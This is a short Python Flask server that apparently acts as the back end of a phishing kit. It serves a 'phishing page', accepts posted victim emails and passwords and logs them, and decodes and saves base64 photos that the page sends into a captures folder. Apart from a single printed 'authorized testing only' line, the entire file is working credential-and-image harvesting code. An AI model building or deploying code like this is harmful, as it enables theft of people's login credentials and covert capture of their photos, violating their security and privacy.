from flask import Flask, request, send_from_directory, jsonify
import base64
import time
import os

app = Flask(__name__, static_folder='.')

# Create captures directory if it doesn't exist
if not os.path.exists('captures'):
    os.makedirs('captures')

@app.route('/')
def index():
    """Serve the main phishing page"""
    return send_from_directory('.', 'index.html')

@app.route('/upload', methods=['POST'])
def upload():
    """Handle image and credential uploads from the phishing page"""
    try:
        # Get JSON data from the request
        data = request.get_json(force=True)
        
        # Check if credentials were provided and log them
        if 'credentials' in data and data['credentials']:
            creds = data['credentials']
            print(f"[CREDENTIALS CAPTURED] Email: {creds.get('email')}, Password: {creds.get('password')}")
        
        # Process image if provided
        if 'image' in data and data['image']:
            img_b64 = data['image']
            
            # Remove data URL prefix if present (e.g., "data:image/jpeg;base64,")
            if ',' in img_b64:
                img_b64 = img_b64.split(',', 1)[1]

            # Decode base64 image data
            img_bytes = base64.b64decode(img_b64)
            
            # Create filename with timestamp
            timestamp = int(time.time()*1000)
            filename = f"capture_{timestamp}.jpg"
            
            # Save image to captures directory
            with open(f'captures/{filename}', 'wb') as f:
                f.write(img_bytes)

            print(f"[PHOTO CAPTURED] Saved: captures/{filename}")
            
            # Return success response
            return jsonify({
                'status': 'success', 
                'message': 'Photo and credentials captured',
                'filename': filename
            })
        else:
            # Return response for credentials-only capture
            return jsonify({
                'status': 'success', 
                'message': 'Credentials captured (no photo)'
            })
        
    except Exception as e:
        # Handle any errors that occur during processing
        print(f"[ERROR] Upload failed: {e}")
        return jsonify({'error': str(e)}), 500

if __name__ == '__main__':
    """Start the Flask server"""
    print(">>> FOR AUTHORIZED TESTING ONLY")
    app.run(host='0.0.0.0', port=5000, debug=True)